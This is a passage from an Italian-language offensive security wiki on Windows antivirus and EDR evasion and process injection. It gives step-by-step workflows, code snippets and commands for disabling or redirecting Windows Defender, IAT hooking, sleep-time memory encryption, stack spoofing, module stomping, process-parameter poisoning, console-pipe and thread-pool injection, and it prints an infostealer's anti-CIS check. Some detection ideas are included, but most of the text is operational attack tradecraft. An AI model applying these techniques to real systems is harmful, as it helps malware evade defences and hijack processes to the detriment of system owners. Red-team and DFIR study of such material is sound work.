4) Verifica che MsMpEng.exe (WinDefend) venga eseguito dal percorso reindirizzato:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Dovresti vedere il nuovo percorso del processo sotto `C:\TMP\AV\` e la configurazione del servizio/il Registro di sistema riflettere tale posizione.

Opzioni post-sfruttamento
- Sideloading di DLL/esecuzione di codice: inserisci o sostituisci le DLL che Defender carica dalla propria directory applicativa per eseguire codice nei processi di Defender. Vedi la sezione precedente: [Sideloading e proxying di DLL](#dll-sideloading--proxying).
- Interruzione/negazione del servizio: rimuovi il collegamento simbolico alla versione, così al successivo avvio il percorso configurato non verrà risolto e Defender non si avvierà:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Nota: questa tecnica, da sola, non consente l'escalation dei privilegi; richiede i diritti di amministratore.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>Hooking API/IAT e spoofing dello stack di chiamate con PIC (stile Crystal Kit)

I red team possono spostare l'elusione in fase di esecuzione dall'impianto C2 direttamente nel modulo bersaglio, applicando hook alla sua Import Address Table (IAT) e instradando API selezionate attraverso codice indipendente dalla posizione (PIC) controllato dall'attaccante. In questo modo l'elusione si estende oltre il limitato insieme di API esposto da molti kit (ad es. CreateProcessA) e le stesse protezioni vengono applicate anche a BOF e DLL di post-sfruttamento.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Approccio di alto livello
- Prepara un blocco PIC accanto al modulo bersaglio usando un loader riflessivo (anteposto o associato). Il PIC deve essere autonomo e indipendente dalla posizione.
- Durante il caricamento della DLL host, percorri IMAGE_IMPORT_DESCRIPTOR e modifica le voci della IAT relative alle importazioni mirate (ad es. CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc) affinché puntino a wrapper PIC essenziali.
- Ogni wrapper PIC esegue le tecniche di elusione prima di passare l'esecuzione all'API reale. Le tecniche tipiche includono:
  - Mascheramento/ripristino della memoria durante la chiamata (ad es. cifrare le regioni del beacon, passare da RWX a RX, modificare i nomi/le autorizzazioni delle pagine), quindi ripristinare la situazione dopo la chiamata.
  - Spoofing dello stack di chiamate: costruisci uno stack apparentemente innocuo e passa all'API bersaglio, in modo che l'analisi dello stack di chiamate rilevi i frame previsti.<sup>[[9]](#references)</sup>
- Per garantire la compatibilità, esporta un'interfaccia che consenta a uno script Aggressor (o equivalente) di registrare le API da sottoporre a hook per Beacon, BOF e DLL di post-sfruttamento.

Perché usare qui l'hooking IAT
- Funziona con qualsiasi codice che utilizzi l'importazione sottoposta a hook, senza modificare il codice dello strumento né dipendere da Beacon per inoltrare API specifiche.
- Copre anche le DLL di post-sfruttamento: applicare un hook a LoadLibrary* consente di intercettare il caricamento dei moduli (ad es. System.Management.Automation.dll, clr.dll) e applicare le stesse tecniche di mascheramento ed elusione dello stack alle relative chiamate API.
- Ripristina l'uso affidabile dei comandi di post-sfruttamento che creano processi contro i rilevamenti basati sullo stack di chiamate, tramite un wrapper per CreateProcessA/W.

Schema minimo di hook IAT (pseudocodice C/C++ x64)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Note
- Applica la patch dopo le rilocazioni/ASLR e prima del primo utilizzo dell'importazione. Loader riflessivi come TitanLdr/AceLdr mostrano come applicare l'hook durante DllMain del modulo caricato.
- Mantieni i wrapper piccoli e compatibili con PIC; risolvi l'API effettiva tramite il valore IAT originale acquisito prima della patch oppure tramite LdrGetProcedureAddress.
- Usa transizioni da RW a RX per il PIC ed evita di lasciare pagine scrivibili ed eseguibili.

Stub per lo spoofing dello stack di chiamate
- Gli stub PIC in stile Draugr costruiscono una catena di chiamate fittizia (con indirizzi di ritorno all'interno di moduli innocui) e poi effettuano il pivot verso l'API reale.
- Questo elude i rilevamenti che si aspettano stack canonici da Beacon/BOF per le API sensibili.
- Abbinalo a tecniche di stack cutting/stack stitching per rientrare nei frame previsti prima del prologo dell’API.

Integrazione operativa
- Aggiungi il loader riflessivo alle DLL post-ex, così che PIC e hook vengano inizializzati automaticamente al caricamento della DLL.
- Usa uno script Aggressor per registrare le API target, così Beacon e BOF possono beneficiare in modo trasparente dello stesso percorso di evasione senza modifiche al codice.

Considerazioni per il rilevamento/DFIR
- Integrità della IAT: voci che rimandano a indirizzi non appartenenti a immagini (heap/anonimi); verifica periodica dei puntatori agli import.
- Anomalie dello stack: indirizzi di ritorno che non appartengono a immagini caricate; passaggi bruschi a PIC non appartenenti a immagini; gerarchia di RtlUserThreadStart incoerente.
- Telemetria del loader: scritture in-process nella IAT, attività precoce di DllMain che modifica i thunk degli import, regioni RX inattese create al caricamento.
- Evasione del caricamento delle immagini: se si intercetta LoadLibrary*, monitorare i caricamenti sospetti di assembly di automazione/CLR correlati a eventi di mascheramento della memoria.

Componenti di base ed esempi correlati
- Loader riflessivi che applicano patch alla IAT durante il caricamento (ad es. TitanLdr, AceLdr)
- Hook di mascheramento della memoria (ad es. simplehook) e PIC con stack cutting (stackcutting)
- Stub PIC per lo spoofing del call stack (ad es. Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>Hooking della IAT in fase di importazione + offuscamento dello sleep (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>Hook della IAT in fase di importazione tramite un PICO residente

Se controlli un loader riflessivo, puoi intercettare gli import **durante** `ProcessImports()`, sostituendo il puntatore del loader a `GetProcAddress` con un resolver personalizzato che verifica prima gli hook:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Crea un **PICO residente** (oggetto PIC persistente) che rimanga attivo dopo che il PIC transitorio del loader si è liberato.
- Esporta una funzione `setup_hooks()` che sovrascrive il resolver degli import del loader (ad es. `funcs.GetProcAddress = _GetProcAddress`).
- In `_GetProcAddress`, salta gli import per ordinal e usa una ricerca degli hook basata su hash, come `__resolve_hook(ror13hash(name))`. Se esiste un hook, restituiscilo; altrimenti delega al vero `GetProcAddress`.
- Registra i target degli hook in fase di link con voci Crystal Palace `addhook "MODULE$Func" "hook"`. L’hook resta valido perché risiede all’interno del PICO residente.

In questo modo si ottiene **il reindirizzamento della IAT in fase di importazione** senza applicare patch alla sezione di codice della DLL caricata dopo il caricamento.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Forzare gli import intercettabili quando il target usa il PEB-walking

Gli hook in fase di importazione si attivano solo se la funzione è effettivamente presente nella IAT del target. Se un modulo risolve le API tramite PEB-walk + hash (senza una voce di import), forza un import reale affinché il percorso `ProcessImports()` del loader possa rilevarlo:

- Sostituisci la risoluzione degli export tramite hash (ad es. `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) con un riferimento diretto come `&WaitForSingleObject`.
- Il compilatore genera una voce IAT, consentendo l'intercettazione quando il loader riflessivo risolve gli import.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Offuscamento in stile Ekko durante sospensione/inattività senza modificare `Sleep()`

Invece di modificare `Sleep`, aggancia le **primitive effettive di attesa/IPC** usate dall'impianto (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Per le attese lunghe, racchiudi la chiamata in una catena di offuscamento in stile Ekko che cifra l'immagine in memoria durante l'inattività:<sup>[[31]](#references)[[27]](#references)</sup>

- Usa `CreateTimerQueueTimer` per pianificare una sequenza di callback che chiamano `NtContinue` con frame `CONTEXT` appositamente predisposti.
- Catena tipica (x64): imposta l'immagine su `PAGE_READWRITE` → cifrala con RC4 tramite `advapi32!SystemFunction032` sull'intera immagine mappata → esegui l'attesa bloccante → decifra con RC4 → **ripristina le autorizzazioni per sezione** scorrendo le sezioni PE → segnala il completamento.
- `RtlCaptureContext` fornisce un modello `CONTEXT`; clonalo in più frame e imposta i registri (`Rip/Rcx/Rdx/R8/R9`) per eseguire ogni passaggio.

Dettaglio operativo: restituisci "success" per le attese lunghe (ad es., `WAIT_OBJECT_0`) affinché il chiamante prosegua mentre l'immagine è mascherata. Questo schema nasconde il modulo agli scanner durante gli intervalli di inattività ed evita la classica firma "`Sleep()` modificata".

Idee per il rilevamento (basate sulla telemetria)
- Raffiche di callback `CreateTimerQueueTimer` che puntano a `NtContinue`.
- Uso di `advapi32!SystemFunction032` su buffer contigui di grandi dimensioni, pari a un'immagine.
- `VirtualProtect` applicato a un intervallo ampio, seguito dal ripristino personalizzato delle autorizzazioni per sezione.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Registrazione CFG a runtime per gadget di offuscamento durante la sospensione

Sui target con CFG abilitato, il primo salto indiretto verso un gadget a metà funzione, come `jmp [rbx]` o `jmp rdi`, in genere provoca l'arresto anomalo del processo con `STATUS_STACK_BUFFER_OVERRUN`, perché il gadget non è presente nei metadati CFG del modulo. Per mantenere attive le catene in stile Ekko/Kraken nei processi protetti:<sup>[[30]](#references)</sup>

- Registra ogni destinazione indiretta usata dalla catena con `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` e voci `CFG_CALL_TARGET_VALID`.
- Per gli indirizzi all'interno di immagini caricate (`ntdll`, `kernel32`, `advapi32`), `MEMORY_RANGE_ENTRY` deve iniziare alla **base dell'immagine** e coprire l'**intera dimensione dell'immagine**.
- Per le aree mappate manualmente/PIC/manomesse, usa invece la **base dell'allocazione** e la dimensione dell'allocazione.
- Contrassegna non solo il gadget di dispatch, ma anche le esportazioni raggiunte indirettamente (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, chiamate di sistema per attesa/eventi) e tutte le sezioni eseguibili controllate dall'attaccante che diventeranno destinazioni indirette.

In questo modo, le catene di sospensione di tipo ROP/JOP passano da "funzionano solo nei processi senza CFG" a una primitiva riutilizzabile per `explorer.exe`, browser, `svchost.exe` e altri endpoint compilati con `/guard:cf`.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>Spoofing dello stack compatibile con CET per thread in sospensione

La sostituzione completa di `CONTEXT` è rumorosa e può causare problemi nei sistemi CET Shadow Stack, perché un `Rip` contraffatto deve comunque corrispondere allo shadow stack hardware. Uno schema più sicuro per mascherare la sospensione è:<sup>[[30]](#references)</sup>

- Scegli un altro thread nello stesso processo e leggi i limiti dello stack del suo `NT_TIB`/TEB (`StackBase`, `StackLimit`) tramite `NtQueryInformationThread`.
- Esegui il backup del TEB/TIB reale del thread corrente.
- Acquisisci il contesto reale del thread in sospensione con `GetThreadContext`.
- Copia **solo** il `Rip` reale nel contesto contraffatto, lasciando invariato lo stato contraffatto di `Rsp`/dello stack.
- Durante l’intervallo di sospensione, copia `NT_TIB` del thread contraffatto nel TEB corrente, così che gli stack walker risalgano all’interno di un intervallo di stack legittimo.
- Al termine dell’attesa, ripristina il TIB originale e il contesto del thread.

In questo modo si preserva un puntatore alle istruzioni coerente con CET, inducendo però in errore gli stack walker EDR che si affidano ai metadati dello stack nel TEB per convalidare la risalita.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>Alternativa basata su APC: Kraken Mask

Se la distribuzione tramite coda timer è troppo riconoscibile, la stessa sequenza di sospensione, cifratura, contraffazione e ripristino può essere eseguita da un thread helper sospeso usando APC accodate:<sup>[[27]](#references)</sup>

- Crea un thread helper con `NtTestAlert` come punto d’ingresso.
- Accoda frame `CONTEXT`/APC preparati con `NtQueueApcThread` e svuota la coda con `NtAlertResumeThread`.
- Memorizza lo stato della catena nell’heap invece che nello stack del thread helper, per evitare di esaurire lo stack predefinito del thread da 64 KB.
- Usa `NtSignalAndWaitForSingleObject` per segnalare atomicamente l’evento di avvio e metterti in attesa.
- Sospendi il thread principale prima di ripristinare il TIB/contesto (`NtSuspendThread` → ripristina → `NtResumeThread`) per ridurre la finestra di race in cui uno scanner potrebbe rilevare uno stack ripristinato solo in parte.

Questo sostituisce la firma `CreateTimerQueueTimer` + `NtContinue` con una firma basata su thread helper/APC, mantenendo gli stessi obiettivi di mascheramento RC4 e contraffazione dello stack.

Ulteriori idee per il rilevamento
- `NtSetInformationVirtualMemory` con `VmCfgCallTargetInformation` poco prima di sospensioni, attese o distribuzione di APC.
- `GetThreadContext`/`SetThreadContext` racchiusi attorno a `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` o `ConnectNamedPipe`.
- `NtQueryInformationThread` seguito da scritture dirette nei limiti dello stack del TEB/TIB del thread corrente.
- Catene `NtQueueApcThread`/`NtAlertResumeThread` che raggiungono indirettamente `SystemFunction032`, `VirtualProtect` o helper per il ripristino dei permessi delle sezioni.
- Uso ripetuto di firme di gadget brevi, come `FF 23` (`jmp [rbx]`) o `FF E7` (`jmp rdi`), come punti di pivot per la distribuzione all’interno di moduli firmati.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Module Stomping di precisione

Il module stomping esegue i payload dalla sezione **`.text` di una DLL già mappata all’interno del processo di destinazione** , invece di allocare memoria eseguibile privata facilmente riconoscibile o caricare una nuova DLL sacrificabile. Il bersaglio della sovrascrittura dovrebbe essere un’immagine **caricata e supportata da un file su disco** , il cui spazio di codice possa contenere il payload senza corrompere percorsi di codice ancora necessari al processo.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Selezione affidabile del bersaglio

Il module stomping ingenuo su moduli comuni come `uxtheme.dll` o `comctl32.dll` è fragile: la DLL potrebbe non essere caricata nel processo remoto e una regione di codice troppo piccola può causare l’arresto anomalo del processo. Un flusso di lavoro più affidabile è:

1. Enumera i moduli del processo di destinazione e mantieni un **elenco di inclusione con i soli nomi** delle DLL già caricate.
2. Compila prima il payload e annotane la **dimensione esatta in byte**.
3. Analizza le DLL candidate su disco e confronta **`.text` `Misc_VirtualSize`** della sezione PE con la dimensione del payload. Questo dato è più importante della dimensione del file, perché riflette la dimensione della sezione eseguibile **quando viene mappata in memoria**.
4. Analizza la **Export Address Table (EAT)** e scegli l'RVA di una funzione esportata come offset iniziale dello stomp.
5. Calcola il **raggio d'impatto**: se il payload supera il limite della funzione selezionata, sovrascriverà le esportazioni adiacenti disposte dopo di essa in memoria.

Esempi tipici di strumenti di ricognizione/selezione usati sul campo:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Note operative
- Preferisci DLL **già caricate** nel processo remoto per evitare la telemetria generata da `LoadLibrary` e dai caricamenti imprevisti di immagini.
- Preferisci esportazioni eseguite raramente dall'applicazione di destinazione; altrimenti, i normali percorsi del codice potrebbero raggiungere i byte sovrascritti prima o dopo la creazione del thread.
- Per gli impianti di grandi dimensioni, spesso occorre passare dall'inserimento dello shellcode come stringa letterale a un **inizializzatore con array di byte e parentesi graffe** , così che l'intero buffer sia rappresentato correttamente nel codice sorgente dell'iniettore.

Idee per il rilevamento
- Scritture remote in **pagine eseguibili supportate da immagini** (`MEM_IMAGE`, `PAGE_EXECUTE*`) anziché nelle più comuni allocazioni private RWX/RX.
- Punti di ingresso delle esportazioni i cui byte in memoria non corrispondono più al file di supporto su disco.
- Thread remoti o cambi di contesto che avviano l'esecuzione all'interno di un'esportazione legittima di una DLL, i cui byte iniziali sono stati modificati di recente.
- Sequenze sospette di `VirtualProtect(Ex)` / `WriteProcessMemory` sulle pagine `.text` di una DLL, seguite dalla creazione di thread.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Avvelenamento dei parametri di processo (P3)

L'avvelenamento dei parametri di processo (P3) è una tecnica di **iniezione di processo ed elusione degli EDR** che evita il classico percorso di scrittura remota (`VirtualAllocEx` + `WriteProcessMemory`). Invece di copiare byte in un processo di destinazione già in esecuzione, sfrutta il fatto che Windows **copia nel processo figlio alcuni parametri di avvio selezionati di `CreateProcessW`** e li memorizza all'interno di `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Dati vettore vulnerabili copiati da `CreateProcessW`

I dati vettore utili sono:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (con `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Vincoli pratici dei dati vettore:

- Per `CreateProcessW`, `lpCommandLine` deve puntare a memoria **scrivibile** e ha un limite di **32.767 caratteri Unicode** , incluso il terminatore nullo.
- `lpEnvironment` deve essere un blocco di ambiente Unicode composto da stringhe `NAME=VALUE\0` consecutive, terminate da un `\0` aggiuntivo.
- `lpReserved` è ufficialmente riservato, quindi la mappatura di `ShellInfo` dovrebbe essere considerata un dettaglio di implementazione anziché un contratto documentato stabile.

Questo trasforma la normale creazione di processi nel **meccanismo primitivo di trasferimento del payload**. L’operatore crea il processo figlio con dati di avvio controllati dall’attaccante e lascia che Windows esegua la copia tra processi.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Flusso di ricerca remota senza API di scrittura remote

Dopo aver creato il processo figlio, individua il buffer copiato usando primitive di **sola lettura** :

1. `NtQueryInformationProcess(ProcessBasicInformation)` → ottenere `PROCESS_BASIC_INFORMATION.PebBaseAddress`
2. Leggere il `PEB` remoto
3. Seguire `PEB.ProcessParameters`
4. Leggere `RTL_USER_PROCESS_PARAMETERS`
5. Usare il puntatore selezionato:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Flusso minimo:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Esecuzione del buffer dei parametri copiato

La regione dei parametri copiata è solitamente `RW`, non eseguibile. Una catena P3 comune è:

1. Creare il processo normalmente (non sospeso)
2. Rendere eseguibile la pagina dei parametri scelta con `NtProtectVirtualMemory` / `VirtualProtectEx`
3. Riutilizzare l’handle del thread principale già restituito in `PROCESS_INFORMATION`
4. Reindirizzare l’esecuzione con `NtSetContextThread` (`CONTEXT_CONTROL`, sovrascrivere `RIP`)

A differenza dei flussi di lavoro classici di dirottamento dei thread, questo **non richiede** `SuspendThread` / `ResumeThread`; il contesto può essere modificato direttamente tramite l’handle del thread principale restituito.

In questo modo si evitano diverse API comunemente monitorate per l’iniezione:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- spesso anche `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Limite dei byte nulli e shellcode a fasi

Tutti e tre i vettori sono **dati stringa o simili a stringhe**, quindi un payload grezzo contenente `0x00` viene troncato durante il trasferimento. Una soluzione pratica consiste in un **primo stadio privo di byte nulli** che ricostruisce le costanti in fase di esecuzione e poi carica un secondo stadio arbitrario.

Un modello semplice consiste nella sintesi di costanti basata su XOR:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

In questo modo il primo stadio può creare stringhe nello stack, argomenti API, percorsi DLL o un loader per shellcode di secondo stadio senza incorporare byte nulli nel parametro trasferito.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>Chiamate API basate sullo stack dal primo stadio

Quando la prima fase deve chiamare API come `LoadLibraryA`, può:

- inserire la stringa o il buffer nello stack del processo bersaglio
- riservare lo **shadow space di 32 byte per x64**
- impostare `RCX`, `RDX`, `R8`, `R9` a valori costanti o a puntatori relativi a `RSP`
- mantenere `RSP` **allineato a 16 byte** prima della chiamata

Una seconda fase può quindi essere copiata dallo stack in un'allocazione `PAGE_READWRITE`, impostata come `PAGE_EXECUTE_READ` con `VirtualProtect` e raggiunta con un salto, evitando un'allocazione RWX diretta.

### <span class="translation-source-anchor" id="detection-ideas"></span>Idee per il rilevamento

Buone opportunità di rilevamento menzionate dagli autori:

- `VirtualProtectEx` / `NtProtectVirtualMemory` che rendono eseguibili le **pagine dei parametri del processo**
- la modifica delle protezioni seguita da `SetThreadContext` / `NtSetContextThread`
- letture remote del `PEB` e poi di `RTL_USER_PROCESS_PARAMETERS`
- valori insolitamente lunghi o ad alta entropia di `lpCommandLine`, `lpEnvironment` o `STARTUPINFO.lpReserved` durante la creazione del processo

### <span class="translation-source-anchor" id="notes"></span>Note

- P3 è un **meccanismo di trasferimento tra processi**, non una primitiva di esecuzione completa di per sé: il parametro copiato richiede comunque una modifica dei permessi per consentirne l'esecuzione e un metodo per reindirizzare l'esecuzione.
- Gli autori hanno preso in considerazione `RtlCreateProcessReflection` / Dirty Vanity, ma l'hanno scartato perché al suo interno raggiunge primitive sospette come `NtWriteVirtualMemory` e `NtCreateThreadEx`.

Per distribuire payload in un processo Windows **esistente** tramite le descrizioni dei thread, seguito dal dirottamento dell'indirizzo di ritorno di un thread in attesa, vedi [Chiamata tramite nome del thread e dirottamento dei thread in attesa](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Iniezione tramite pipe dello STDIN della console

Anche un processo figlio di una console interattiva può essere usato come **primitiva di trasferimento del payload**. L'iniettore reindirizza lo standard input del processo figlio a una pipe e invia un marcatore seguito dallo shellcode. Dopo che il programma console legge i dati nella propria memoria privata, l'iniettore individua quel buffer, lo rende eseguibile e reindirizza un thread figlio verso di esso. In questo modo si evitano `VirtualAllocEx` e `WriteProcessMemory`, ma si tratta comunque di iniezione di processo, non di un bypass EDR generico.<sup>[[41]](#references)</sup>

Nonostante la descrizione parli di «named pipe», l'implementazione di riferimento chiama `CreatePipe`, che crea una **pipe anonima**. Windows implementa internamente le pipe anonime tramite oggetti pipe con nomi univoci, ma la PoC non seleziona alcun percorso `\\.\pipe\<name>` né chiama `CreateNamedPipe`. Crea handle ereditabili con un descrittore di sicurezza predefinito, inserisce l'handle di lettura in `STARTUPINFO.hStdInput`, imposta `STARTF_USESTDHANDLES` e avvia un nuovo processo figlio abilitando l'ereditarietà degli handle. Pertanto, questo PoC avvia l’eseguibile console fornito; non collega la pipe a un processo esistente.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>Flusso di lavoro di riferimento

L’implementazione usa la seguente sequenza:<sup>[[41]](#references)</sup>

1. Crea coppie di pipe anonime per `STDIN` e `STDOUT` del processo figlio. Disabilita l’ereditarietà dei due handle sul lato del processo padre e, dopo la creazione del processo, chiudi nel padre i duplicati sul lato del processo figlio.
2. Avvia un eseguibile interattivo, ad esempio `netsh.exe` o `nslookup.exe`, con `CREATE_NEW_CONSOLE`. Il processo figlio eredita gli handle standard reindirizzati.
3. Invia l’intero array binario `rawData` con `WriteFile` attraverso l’handle `STDIN` sul lato del processo padre. Il programma console consuma i byte e ne conserva una copia in una delle proprie regioni private allocate.
4. Esplora lo spazio degli indirizzi del processo figlio con `VirtualQueryEx`, legge le regioni candidate `MEM_PRIVATE` con `ReadProcessMemory` e cerca il marcatore all’inizio di `rawData`.
5. Imposta il buffer individuato su `PAGE_EXECUTE_READWRITE` con `VirtualProtectEx`.
6. Individua il thread principale, lo sospende, imposta `RIP` su `found_address + 0x19` con `NtSetContextThread` e lo riprende.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

L’implementazione fornita è specifica per x64: modifica `CONTEXT.Rip` e il payload incorporato è shellcode x64. `rawData` inizia con un marcatore di 25 byte, quindi i byte eseguibili iniziano all’offset esadecimale `0x19`. Quando sostituisci il payload, mantieni questa struttura oppure aggiorna insieme il marcatore, il vettore di ricerca, la dimensione dell’array e l’offset di esecuzione. I commenti nel codice sorgente indicano inoltre `0x0A`, `0x0D` e `0x1A` come caratteri non validi. Questo flusso di lavoro non modifica il token né i privilegi del processo figlio.<sup>[[41]](#references)</sup>

Per esempi di piccoli helper nativi e di compilazione dei payload, consulta [Payload Windows in C](windows-local-privilege-escalation/windows-c-payloads.md).

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Iniezione di DLL tramite callback del pool di thread senza shellcode (DLLParty)

DLLParty adatta l’iniezione nel pool di thread in stile PoolParty per fare in modo che un worker esistente del processo di destinazione chiami `LoadLibraryA`, anziché eseguire uno stub di callback iniettato. Il meccanismo di dispatch è un completamento `TP_DIRECT` accodato alla porta di completamento I/O del pool di destinazione. Questo non aggira le autorizzazioni del processo: il PoC chiama `OpenProcess(PROCESS_ALL_ACCESS)` e richiede memoria del processo di destinazione leggibile e scrivibile, oltre a handle duplicabili della worker factory e della porta di completamento.<sup>[[46]](#references)[[47]](#references)</sup>

Su Windows x64, il worker passa in `RCX`, il primo argomento della callback, un puntatore alla `TP_CALLBACK_INSTANCE` allocata sullo stack. `LoadLibraryA` interpreta lo stesso puntatore come `LPCSTR`. Nel percorso testato, `TppWorkerThread` costruisce il puntatore in `RSP+0x178`, mentre la prima scrittura ordinaria nell’oggetto avviene in `RSP+0x1d0`. Di conseguenza, un percorso DLL con terminazione null che rientra in questo prefisso di 0x58 byte può occupare l’inizio dell’istanza senza essere sovrascritto prima del dispatch. Si tratta di un’osservazione specifica della build, non di una garanzia documentata dell’ABI di Windows.<sup>[[46]](#references)[[47]](#references)</sup>

Il flusso di lavoro di riferimento è il seguente:<sup>[[46]](#references)[[47]](#references)</sup>

1. Enumera gli handle del processo di destinazione con `NtQuerySystemInformation(SystemHandleInformation)` e individua `TpWorkerFactory` interrogando i tipi di oggetto. Duplica un handle della worker factory e interroga `WorkerFactoryBasicInformation`; `StartParameter` fornisce il `TP_POOL` remoto. Salta le factory con `TotalWorkerCount == 0`.
2. Leggere `TP_POOL.CompletionPort` e scorrere l'elenco privato dei worker del pool. Nella build x64 di Windows 10 19045 testata (`ntdll.dll 10.0.19041.4842`), la testa si trova a `pool+0x60`; ogni collegamento è a `worker+0x10`, quindi lo slot dell'istanza di callback a `worker+0x38` corrisponde a `link+0x28`. Il PoC verifica l'allineamento dei puntatori, la reciprocità dei collegamenti, l'appartenenza al pool, gli ID dei thread non nulli, i nodi ripetuti e la stabilità della testa dell'elenco.
3. Scrivere il percorso della DLL in **ogni** slot dei worker individuati, perché il completamento accodato può essere gestito da qualsiasi worker. Inserire un `TP_DIRECT` con `Callback = LoadLibraryA` nella memoria scrivibile del processo di destinazione. Il PoC usa `last_slot-0x500` nello stack di un worker anziché `VirtualAllocEx`; l'offset è sperimentale e non deve sovrapporsi ai dati attivi dello stack.
4. Duplicare l'handle della porta di completamento del processo di destinazione e chiamare `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`. L'indirizzo remoto di `TP_DIRECT` è la chiave di completamento. Un worker esistente invoca quindi `LoadLibraryA` con il puntatore all'istanza di callback sovrascritto, caricando una DLL già accessibile al processo di destinazione.

Il PoC accetta un PID di destinazione (`DLLParty.exe <target_pid>`) e usa un percorso DLL hardcoded in `DLLParty.cpp`; prima di compilare un eseguibile x64, impostare un percorso accessibile al processo di destinazione. Usa inoltre l'indirizzo di `LoadLibraryA` del proprio processo come callback remota, quindi presuppone che tale indirizzo sia valido nel processo di destinazione. Il codice non verifica che la lunghezza del percorso rientri nel prefisso di 0x58 byte, né che l'attraversamento dei worker abbia trovato uno slot prima di indicizzare l'ultimo elemento. Rivalidare gli offset privati, la disposizione dello stack e lo spazio scrivibile per la build di destinazione. Omettere `CreateRemoteThreadEx`, lo shellcode e `VirtualAllocEx` non elimina le scritture tra processi né la telemetria del caricamento della DLL.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>Tecniche di SantaStealer per l'elusione fileless e il furto di credenziali

SantaStealer (noto anche come BluelineStealer) mostra come i moderni infostealer combinino l'elusione degli antivirus, le tecniche anti-analisi e l'accesso alle credenziali in un unico flusso operativo.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Controllo della lingua della tastiera e ritardo anti-sandbox

- Un flag di configurazione (`anti_cis`) enumera i layout di tastiera installati tramite `GetKeyboardLayoutList`. Se viene rilevato un layout cirillico, il campione crea un marcatore `CIS` vuoto e termina prima di avviare i moduli di furto, evitando così di attivarsi nelle aree geografiche escluse e lasciando al contempo un artefatto utile per la ricerca delle minacce.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
